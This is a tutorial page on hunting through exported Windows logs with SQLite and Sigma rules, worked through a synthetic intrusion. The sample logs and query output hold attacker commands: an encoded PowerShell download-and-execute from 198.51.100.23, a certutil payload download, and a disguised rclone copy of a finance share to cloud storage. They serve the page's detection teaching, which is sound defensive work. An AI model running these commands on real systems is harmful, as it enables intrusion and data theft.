---
icon: sqlite
title: SQLite
description: Hunt through exported logs on a laptop with Sigma rules and plain SQL, no server needed.
badges: ["incident response", "offline hunting"]
---

> [!TIP] Do this
> Load each log source into its own table named after its Sigma category, point the backend at it with a ten-line pipeline, and declare every text column `COLLATE NOCASE`. Then sweep SigmaHQ over the case before you write a single query by hand.

SQLite is the tool you'll want on the first day of an incident, when someone hands you a zip of exported logs and there's no SIEM in reach. You're also better off with it when the SIEM belongs to the client and you can't vouch for what it ingested. SQLite runs from one file, `sqlite3` ships with macOS and most Linux distributions, and the [SQLite backend](https://github.com/SigmaHQ/pySigma-backend-sqlite) turns any Sigma rule into one `SELECT` statement. Once the logs are in a table, you can run all of SigmaHQ against them in under a second and then switch to stacking queries that a Sigma rule can't express.

It's the wrong tool for anything that has to run continuously. There is no scheduler, no alerting and no concurrent writers, so once the case turns into "watch for this from now on", move the rule into your SIEM.

## The table comes first

Every query the backend writes starts with `SELECT * FROM logs`. That table name is the backend's default, and it assumes Zircolite's layout of one wide table with a column for every field of every event. You can change it per conversion with `-O table=process_creation`, or per rule with a pipeline that sets the `table` state from the rule's log source. You'll want the pipeline. The pipeline below sends `process_creation` rules to a `process_creation` table and Security log rules to a `security` table.

```sigma live targets="sqlite" [Whoami with /all]
title: Enumerate All Information With Whoami.EXE
logsource:
  category: process_creation
  product: windows
detection:
  selection_main_img:
    - Image|endswith: '\whoami.exe'
    - OriginalFileName: 'whoami.exe'
  selection_main_cli:
    CommandLine|contains|windash: ' -all'
  condition: all of selection_main_*
level: medium
```
```yaml pipeline focus="4-9"
name: hunt.db tables
priority: 100
transformations:
  - id: process_creation_table
    type: set_state
    key: table
    val: process_creation
    rule_conditions:
      - type: logsource
        category: process_creation
  - id: security_table
    type: set_state
    key: table
    val: security
    rule_conditions:
      - type: logsource
        service: security
```
```json events
[
  {"Image": "C:\\Windows\\System32\\whoami.exe", "OriginalFileName": "whoami.exe", "CommandLine": "whoami /all", "User": "CONTOSO\\m.okafor", "_expect": true, "_note": "Attacker on the jump host"},
  {"Image": "C:\\Windows\\System32\\whoami.exe", "OriginalFileName": "whoami.exe", "CommandLine": "whoami  /all", "User": "CONTOSO\\a.patel-adm", "_expect": true, "_note": "Admin checking a token, a true match you still have to triage"},
  {"Image": "C:\\Windows\\System32\\whoami.exe", "OriginalFileName": "whoami.exe", "CommandLine": "whoami", "_expect": false, "_note": "Plain whoami is not the rule's concern"}
]
```

You'll want one table per log source despite the extra pipeline, as Sysmon and the Security log share almost no fields. A combined table is mostly empty cells, every index covers rows that can't match, and a stacking query has to remember to filter by channel. With separate tables, `GROUP BY ParentImage` over `process_creation` means what it says.

The backend has one hard requirement of the table, which is that every column a rule names must exist. A query that mentions a missing column fails to prepare, so build the schema from the full field list of the event type instead of from the fields your sample happens to contain. The example below does this for Sysmon event 1 and for events 4624 and 4625.

## Building the case database

The [`examples/sqlite-hunt`](https://github.com/northsh/detection.studio/tree/main/examples/sqlite-hunt) folder holds a week of made-up telemetry from the contoso.local domain, 428 events from six workstations, a jump host and a file server. Somewhere in it's an intrusion. `build.py` reads `events.jsonl` and writes `hunt.db` with the two tables, `COLLATE NOCASE` on every text column and an index on the columns the hunts below group by.

```bash
cd examples/sqlite-hunt
python3 build.py
pip install sigma-cli pysigma-backend-sqlite==2.3.0
```

```text
process_creation: 335 rows
security: 93 rows
```

`COLLATE NOCASE` matters because Sigma compares strings without case, and SQLite's `=` doesn't. The backend writes `contains`, `startswith` and `endswith` as `LIKE`, which already ignores ASCII case, but a plain value such as `OriginalFileName: 'whoami.exe'` becomes `OriginalFileName='whoami.exe'`, and that misses `WHOAMI.EXE` on an ordinary column. If you can't control the schema, convert with `-O collate_nocase=true` and the backend adds the collation to each comparison instead.

Before running anything, check what time range you hold. A busy domain controller's Security log can roll over in hours, and a rule that finds nothing in a two-hour export proves far less than one that finds nothing in a month.

```bash
sqlite3 -header -column hunt.db "SELECT 'process_creation' AS tbl, count(*) AS rows, min(timestamp) AS first, max(timestamp) AS last FROM process_creation UNION ALL SELECT 'security', count(*), min(timestamp), max(timestamp) FROM security"
```

```text
tbl               rows  first                     last
----------------  ----  ------------------------  ------------------------
process_creation  335   2026-11-02T01:14:00.000Z  2026-11-08T20:10:00.000Z
security          93    2026-11-02T07:34:03.000Z  2026-11-06T09:32:00.000Z
```

For real cases, [evtx_dump](https://github.com/omerbenamram/evtx) turns EVTX (Windows event log) files into JSON Lines with `-o jsonl --separate-json-attributes`, and adding `--recover-records` pulls back records still sitting in the free space of a cleared log. Flatten the `Event.EventData` keys and the same `build.py` loop loads them.

You can skip the flattening step when the export is already JSON. Load each record into a single `doc` column and put a view per log source over it, with SQLite's `->>` operator pulling each Sigma field out by path. Give every view column `COLLATE NOCASE`, as the `->>` result carries no collation and `OriginalFileName='whoami.exe'` then misses `WHOAMI.EXE`. A test with SQLite 3.53 returned no rows from the plain view and one row from the one with the collation.

```sql [views.sql]
CREATE TABLE raw (doc TEXT);
CREATE VIEW process_creation AS
SELECT doc->>'$.Event.EventData.Image'            COLLATE NOCASE AS Image,
       doc->>'$.Event.EventData.OriginalFileName' COLLATE NOCASE AS OriginalFileName,
       doc->>'$.Event.EventData.CommandLine'      COLLATE NOCASE AS CommandLine
FROM raw
WHERE doc->>'$.Event.System.EventID' = 1;
```

The backend's `SELECT * FROM process_creation` runs against the view unchanged, and a new field is one more line in the view instead of a reload of the case.

## Sweeping SigmaHQ first

The first hunt to run on any case database is all of SigmaHQ's rules for the log sources it holds, because it costs a second and shows where to look. The `zircolite` output format writes every converted rule into one JSON file with its title and level, and [`sweep.py`](https://github.com/northsh/detection.studio/blob/main/examples/sqlite-hunt/sweep.py) runs each query and prints the rules that matched. It also registers a `regexp` function, because SQLite parses `REGEXP` but ships no implementation, and Python's `sqlite3` module doesn't add one.

```bash
git clone --depth 1 https://github.com/SigmaHQ/sigma
sigma convert -t sqlite -f zircolite -p tables.yml -s sigma/rules/windows/process_creation/ > rules.json
python3 sweep.py rules.json
```

```text
high             1  PUA - Rclone Execution
high             1  PowerShell Base64 Encoded IEX Cmdlet
high             1  Suspicious Encoded PowerShell Command Line
high             1  Suspicious File Downloaded From Direct IP Via Certutil.EXE
high             1  Suspicious PowerShell Encoded Command Patterns
high             1  Suspicious Process Masquerading As SvcHost.EXE
high             1  System File Execution Location Anomaly
high             1  Uncommon Svchost Command Line Parameter
medium           1  Potential Recon Activity Via Nltest.EXE
medium           1  Suspicious Download Via Certutil.EXE
medium           1  Suspicious Execution of Powershell with Base64
medium           1  Uncommon Svchost Parent Process
medium           2  Enumerate All Information With Whoami.EXE
medium           2  Suspicious Group And Account Reconnaissance Activity Using Net.EXE
medium          56  Change PowerShell Policies to an Insecure Level
low              1  Nltest.EXE Execution
low              2  Local Accounts Discovery
low             57  Non Interactive PowerShell Process Spawned

1193 rules, 18 matched, 1 failed
  failed: Uncommon Child Process Of Conhost.EXE: no such column: Provider_Name
```

You should read the counts before the titles. Eighteen rules matched, and two of them account for 113 of the hits, which is the signature of a management agent and rarely of an attacker. Every other rule matched once or twice, and they cluster around certutil, an encoded PowerShell command and something that calls itself `svchost.exe` but lives outside `System32`. That cluster is the place to start reading. The one failure is a rule that needs a field from a different event type, which is the missing-column rule from earlier doing its job.

### Removing the agent noise

Before reading on, look at the two noisy rules and try to write the [filter](/docs/pipelines/filters) that removes them without hiding an attacker who also runs PowerShell with `-ExecutionPolicy Bypass`.

```bash
sqlite3 -header -column hunt.db "SELECT ParentImage, count(*) AS n, min(CommandLine) AS sample FROM process_creation WHERE Image LIKE '%\powershell.exe' GROUP BY ParentImage"
```

```text
ParentImage                  n   sample
---------------------------  --  ----------------------------------------------------------------------------------------------------------------------------------------------------------------
C:\Windows\CCM\CcmExec.exe   56  "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -NoLogo -NonInteractive -ExecutionPolicy Bypass -File C:\Windows\CCM\SystemTemp\CompliancePolicy.ps1
C:\Windows\System32\cmd.exe  1   powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADgALgA1ADEALgAxADAAMAAuADIAMwAvAGEALgBwAHMAMQAnACkA
```

Filtering on the parent alone would also hide an attacker who has taken over the Configuration Manager client, so the filter pins both the parent and the script folder, and it applies only to the two rules by ID. The remaining hit on "Non Interactive PowerShell Process Spawned" is the attacker's encoded command.

```yaml [filters.yml]
title: Configuration Manager compliance scripts
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 87e3c4e8-a6a8-4ad9-bb4f-46e7ff99a180 # Change PowerShell Policies to an Insecure Level
    - f4bbd493-b796-416e-bbf2-121235348529 # Non Interactive PowerShell Process Spawned
  selection:
    ParentImage: 'C:\Windows\CCM\CcmExec.exe'
    CommandLine|contains: '\CCM\SystemTemp\'
  condition: not selection
```

```bash
sigma convert -t sqlite -f zircolite -p tables.yml --filter filters.yml -s sigma/rules/windows/process_creation/ > rules.json
python3 sweep.py rules.json | tail -4
```

```text
low              1  Non Interactive PowerShell Process Spawned
low              2  Local Accounts Discovery

1193 rules, 17 matched, 1 failed
```

### Sweeping the Security log

The `security` table gets the same treatment from SigmaHQ's `builtin/security` folder, and the tables pipeline sends each of those rules to it.

```bash
sigma convert -t sqlite -f zircolite -p tables.yml -s sigma/rules/windows/builtin/security/ > security.json
python3 sweep.py security.json
```

```text
high             1  External Remote SMB Logon from Public IP
medium           1  External Remote RDP Logon from Public IP
medium          23  Failed Logon From Public IP

146 rules, 3 matched, 116 failed
  failed: AD Object WriteDAC Access: no such column: ObjectServer
  failed: Windows Defender Exclusion Registry Key - Write Access Requested: no such column: AccessList
  ...
```

The 116 failures look alarming, but they come from rules about event IDs this export doesn't hold, such as object access (4662 and 4663) or explicit credentials (4648), whose columns `build.py` didn't create. A failure is more useful than a silent empty result, because it shows which parts of the Security log the case is missing. The three hits all point at `203.0.113.45`, which sprayed 23 names and then logged on to the jump host twice, and the [spray section](#spray-then-success) below follows that address.

## Reading one rule's hits

A sweep says which rules matched, and the next step is to read the rows. The converted query is an ordinary `SELECT *`, so wrap it in a subquery to choose the columns, which keeps the output readable without editing the rule. The SigmaHQ rule [Enumerate All Information With Whoami.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_whoami_all_execution.yml) matched twice.

```bash
sigma convert -t sqlite -p tables.yml sigma/rules/windows/process_creation/proc_creation_win_whoami_all_execution.yml -o whoami.sql
sqlite3 -header -column hunt.db "SELECT timestamp, Computer, User, CommandLine FROM ($(cat whoami.sql))"
```

```text
timestamp                 Computer              User                 CommandLine
------------------------  --------------------  -------------------  ------------
2026-11-04T09:34:00.000Z  JUMP01.contoso.local  CONTOSO\a.patel-adm  whoami  /all
2026-11-06T01:57:09.114Z  JUMP01.contoso.local  CONTOSO\m.okafor     whoami /all
```

Both rows come from the jump host. One is an administrator during working hours, the other is `m.okafor` at two in the morning, and that's the account to follow. Filtering the administrator out would be a mistake, because one match a week is cheap to triage and a filter on the jump host would also hide the next intruder there. Pass `-o` to sigma-cli instead of redirecting standard output, so nothing but SQL reaches the file.

## Stacking parent and child

SigmaHQ rules find what someone has seen before. Stacking finds what is rare in this particular network, and it needs nothing but `GROUP BY`. The query below counts every parent and child pair by file name, then sorts the rarest first, with the number of hosts as a tie-breaker. The nested `replace` and `rtrim` take the file name from a Windows path, because SQLite has no basename function.

```sql [stack.sql]
SELECT lower(replace(ParentImage, rtrim(ParentImage, replace(ParentImage, '\', '')), '')) AS parent,
       lower(replace(Image, rtrim(Image, replace(Image, '\', '')), '')) AS child,
       count(*) AS events,
       count(DISTINCT Computer) AS hosts
FROM process_creation
GROUP BY parent, child
ORDER BY events, hosts
LIMIT 12;
```

```text
parent        child              events  hosts
------------  -----------------  ------  -----
chrome.exe    zoominstaller.exe  1       1
cmd.exe       certutil.exe       1       1
cmd.exe       nltest.exe         1       1
cmd.exe       powershell.exe     1       1
cmd.exe       svchost.exe        1       1
svchost.exe   rdpclip.exe        1       1
cmd.exe       whoami.exe         2       1
cmd.exe       net.exe            4       1
explorer.exe  cmd.exe            4       1
net.exe       net1.exe           4       1
code.exe      python.exe         5       1
explorer.exe  mmc.exe            5       1
```

Twelve rows out of 21 pairs, and the story is already there. A shell started `svchost.exe`, which the Service Control Manager should own (see [masquerading](/docs/deeper/masquerading)), alongside certutil, nltest and PowerShell, all on one host. The Zoom installer and the Python test run are the ordinary rare things every network has, and on a real case you would spend most of your time ruling out rows like those. Stack by full path instead of file name when you hunt for [renamed binaries](/docs/deeper/renamed), and by `CommandLine` with the numbers stripped when you hunt for scripts.

## Finding first-seen activity

Stacking ranks by rarity over the whole export. A first-seen query asks a sharper question, namely which things appeared for the first time after a cut-off, and it works best when you've a quiet baseline before the suspected start of the intrusion. Here every event before 6 November is the baseline, which is the same idea as the [baselines](/docs/method/baselines) page, run over a laptop-sized dataset.

```bash
sqlite3 -header -column hunt.db "SELECT Image, min(timestamp) AS first_seen, count(*) AS events, count(DISTINCT Computer) AS hosts FROM process_creation GROUP BY Image HAVING first_seen >= '2026-11-06' ORDER BY first_seen"
```

```text
Image                             first_seen                events  hosts
--------------------------------  ------------------------  ------  -----
C:\Windows\System32\rdpclip.exe   2026-11-06T01:55:19.114Z  1       1
C:\Windows\System32\nltest.exe    2026-11-06T01:58:19.114Z  1       1
C:\Windows\System32\certutil.exe  2026-11-06T02:03:43.114Z  1       1
C:\ProgramData\svchost.exe        2026-11-06T02:09:11.114Z  1       1
```

The same query over the Security table finds accounts signing in to hosts they haven't used before. Grouping by logon type separates an RDP session (type 10) from a network logon to a file share (type 3), and both matter here.

```bash
sqlite3 -header -column hunt.db "SELECT TargetUserName AS user, Computer, LogonType, min(timestamp) AS first_seen, count(*) AS logons FROM security WHERE EventID = 4624 GROUP BY user, Computer, LogonType HAVING first_seen >= '2026-11-06' ORDER BY first_seen"
```

```text
user      Computer              LogonType  first_seen                logons
--------  --------------------  ---------  ------------------------  ------
m.okafor  JUMP01.contoso.local  3          2026-11-06T01:54:56.114Z  1
m.okafor  JUMP01.contoso.local  10         2026-11-06T01:54:59.114Z  1
m.okafor  FS01.contoso.local    3          2026-11-06T02:09:12.114Z  1
```

`m.okafor` had not touched the jump host or the file server before, and the file server logon arrives one second after the fake `svchost.exe` started copying `\\FS01\Finance`.

## Walking the process tree

Stacking and first-seen queries give you single rows, and the next question is what started them. Sysmon records each process's `ProcessId` and `ParentProcessId`, so a recursive common table expression can walk from the RDP session's `explorer.exe` down through each process it spawned. Ordering the recursion by depth, descending, makes SQLite go depth first, which prints the tree in the order you would draw it.

```sql [tree.sql]
WITH RECURSIVE tree(pid, depth, ts, cmd) AS (
  SELECT ProcessId, 0, timestamp, CommandLine
  FROM process_creation
  WHERE Computer = 'JUMP01.contoso.local' AND User = 'CONTOSO\m.okafor'
    AND Image LIKE '%\explorer.exe'
  UNION ALL
  SELECT p.ProcessId, t.depth + 1, p.timestamp, p.CommandLine
  FROM process_creation p
  JOIN tree t ON p.ParentProcessId = t.pid
  WHERE p.Computer = 'JUMP01.contoso.local' AND p.timestamp >= t.ts
  ORDER BY 2 DESC
)
SELECT substr(ts, 12, 8) AS time,
       substr('        ', 1, depth * 2) || substr(cmd, 1, 60) AS process_tree
FROM tree;
```

```text
time      process_tree
--------  ----------------------------------------------------------------
01:55:21  C:\Windows\Explorer.EXE
01:56:30    "C:\Windows\system32\cmd.exe"
01:57:09      whoami /all
01:57:40      net group "Domain Admins" /domain
01:57:40        C:\Windows\system32\net1 group "Domain Admins" /domain
01:58:19      nltest /dclist:contoso.local
02:01:04      powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0AT
02:03:43      certutil.exe -urlcache -split -f http://198.51.100.23/rc.exe
02:09:11      C:\ProgramData\svchost.exe copy \\FS01\Finance mega:fin --tr
```

One `cmd.exe` session ran the whole chain, which is the hands-on-keyboard shape you rarely get from malware. Windows reuses process IDs, so the join also requires the same host and a child that started after its parent. On real Sysmon data, join on `ProcessGuid` and `ParentProcessGuid` instead, which are unique, but this export leaves them empty.

## A timeline across tables

The process tree starts at the RDP session, and the Security table holds what came before it. A `UNION ALL` over both tables, cut to the jump host and the half hour around the logon, puts them on one timeline. The Security half groups by event ID, logon type and address, so 23 failed logons read as one row.

```sql [timeline.sql]
SELECT substr(min(timestamp), 12, 8) AS time, 'security' AS source, count(*) AS n,
       EventID || ' type ' || LogonType || ' from ' || IpAddress AS event
FROM security
WHERE Computer = 'JUMP01.contoso.local'
  AND timestamp BETWEEN '2026-11-06T01:50' AND '2026-11-06T02:15'
GROUP BY EventID, LogonType, IpAddress
UNION ALL
SELECT substr(timestamp, 12, 8), 'process', 1, User || ' ' || substr(CommandLine, 1, 40)
FROM process_creation
WHERE Computer = 'JUMP01.contoso.local'
  AND timestamp BETWEEN '2026-11-06T01:50' AND '2026-11-06T02:15'
ORDER BY time;
```

```text
time      source    n   event
--------  --------  --  ---------------------------------------------------------
01:52:11  security  23  4625 type 3 from 203.0.113.45
01:54:56  security  1   4624 type 3 from 203.0.113.45
01:54:59  security  1   4624 type 10 from 203.0.113.45
01:55:19  process   1   CONTOSO\m.okafor rdpclip
01:55:21  process   1   CONTOSO\m.okafor C:\Windows\Explorer.EXE
01:56:30  process   1   CONTOSO\m.okafor "C:\Windows\system32\cmd.exe"
01:57:09  process   1   CONTOSO\m.okafor whoami /all
01:57:40  process   1   CONTOSO\m.okafor net group "Domain Admins" /domain
01:57:40  process   1   CONTOSO\m.okafor C:\Windows\system32\net1 group "Domain A
01:58:19  process   1   CONTOSO\m.okafor nltest /dclist:contoso.local
02:01:04  process   1   CONTOSO\m.okafor powershell.exe -nop -w hidden -enc SQBFA
02:03:43  process   1   CONTOSO\m.okafor certutil.exe -urlcache -split -f http://
02:09:11  process   1   CONTOSO\m.okafor C:\ProgramData\svchost.exe copy \\FS01\F
```

The attacker needed about three minutes from the first failed logon to a desktop, and fourteen more to start copying the finance share. The last section shows how they got the password.

## Spray, then success

The last question is how `m.okafor` got in. A hand-written query answers it by counting failed logons per source address and joining back to any success from the same address afterwards. Loopback failures are someone mistyping a password at the console, so they stay out.

```sql [spray.sql]
WITH failures AS (
  SELECT IpAddress,
         count(*) AS failed,
         count(DISTINCT TargetUserName) AS users,
         sum(SubStatus = '0xc0000064') AS unknown_users,
         min(timestamp) AS first_failure
  FROM security
  WHERE EventID = 4625 AND IpAddress NOT IN ('127.0.0.1', '::1', '-')
  GROUP BY IpAddress
)
SELECT f.*, group_concat(DISTINCT s.TargetUserName) AS later_success
FROM failures f
LEFT JOIN security s
  ON s.EventID = 4624 AND s.IpAddress = f.IpAddress AND s.timestamp > f.first_failure
GROUP BY f.IpAddress
ORDER BY users DESC;
```

```text
IpAddress     failed  users  unknown_users  first_failure             later_success
------------  ------  -----  -------------  ------------------------  -------------
203.0.113.45  23      23     12             2026-11-06T01:52:11.066Z  m.okafor
```

Twenty-three failures against 23 different names, 12 of which don't exist (`0xc0000064`), then a success for an account that wasn't in the failure list. That's a [password spray](/docs/deeper/spraying) that guessed a name from a list the attacker had and a password that worked.

### Spray as a correlation rule

SQLite is the cheapest place to test a Sigma correlation rule, because backend 2.3.0 converts every correlation type into one SQL statement with window functions, and the Studio's evaluator doesn't check correlation thresholds. The rule below counts distinct user names per source address over ten minutes.

```sigma live targets="sqlite" [spray-correlation.yml]
title: Failed logon
name: failed_logon
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4625
  condition: selection
---
title: Password spray from one source
correlation:
  type: value_count
  rules:
    - failed_logon
  group-by:
    - IpAddress
  timespan: 10m
  condition:
    field: TargetUserName
    gte: 10
level: high
```
```yaml pipeline
name: hunt.db security table
priority: 100
transformations:
  - id: security_table
    type: set_state
    key: table
    val: security
    rule_conditions:
      - type: logsource
        service: security
```

Save the rule as `spray-correlation.yml`. The generated SQL runs to about 3,800 characters, so rather than read it, run it. It returns one row per window that crossed the threshold, which for a spray is one row per failed logon after the tenth, so group the output to get one alert per source.

```bash
sigma convert -t sqlite -p tables.yml spray-correlation.yml -o spray.sql
sqlite3 -header -column hunt.db "SELECT group_keys, count(*) AS windows, datetime(min(window_end), 'unixepoch') AS first_alert, max(metric_value) AS max_users FROM ($(cat spray.sql)) GROUP BY group_keys"
```

```text
group_keys                    windows  first_alert          max_users
----------------------------  -------  -------------------  ---------
{"IpAddress":"203.0.113.45"}  14       2026-11-06 01:53:22  23
```

The rule would have fired 94 seconds before the successful logon, which is the number you take to the team that owns the jump host.

## Other offline tools

SQLite is the right choice when you want to ask your own questions of the data. When you only want SigmaHQ's verdict over a folder of EVTX files, the tools below skip the loading step, and one of them is worth running in parallel on the first day.

| Tool | Use it for |
|---|---|
| [Zircolite](https://github.com/wagga40/Zircolite) | The same backend over EVTX, JSON or a saved database. `--dbfile case.db` keeps the database so you can query it with the SQL on this page. |
| [Chainsaw](https://github.com/WithSecureLabs/chainsaw) | Fast keyword search and Sigma hunting across EVTX, with a mapping file such as `mappings/sigma-event-logs-all.yml`. |
| [Hayabusa](https://github.com/Yamato-Security/hayabusa) | A timeline of the incident, with noisy rules off by default. Add `--scan-all-evtx-files` for exports that merge channels. |

When the case is over, the useful queries from it become rules. Open the stacking or first-seen idea in the [Studio](/), write it as Sigma with test events taken from `events.jsonl`, and convert it for the SIEM that will run it from now on.

## References

- [pySigma SQLite backend](https://github.com/SigmaHQ/pySigma-backend-sqlite)
- [SQLite: Datatypes and collation](https://www.sqlite.org/datatype3.html#collation)
- [SQLite: LIKE, GLOB and REGEXP](https://www.sqlite.org/lang_expr.html#like)
- [SQLite CLI](https://www.sqlite.org/cli.html)
- [SigmaHQ: Enumerate All Information With Whoami.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_whoami_all_execution.yml)
- [SigmaHQ: Rclone execution](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_pua_rclone_execution.yml)
- [Sigma meta filters](https://sigmahq.io/docs/meta/filters.html)
- [Sigma correlation rules](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-correlation-rules-specification.md)
- [evtx (evtx_dump)](https://github.com/omerbenamram/evtx)
- [Zircolite](https://github.com/wagga40/Zircolite)
- [Chainsaw](https://github.com/WithSecureLabs/chainsaw)
- [Hayabusa](https://github.com/Yamato-Security/hayabusa)
- [SANS ISC: Chainsaw, hunt, search, and extract event log records](https://isc.sans.edu/diary/29066)
- [WithSecure Labs: Chainsaw](https://labs.withsecure.com/tools/chainsaw)
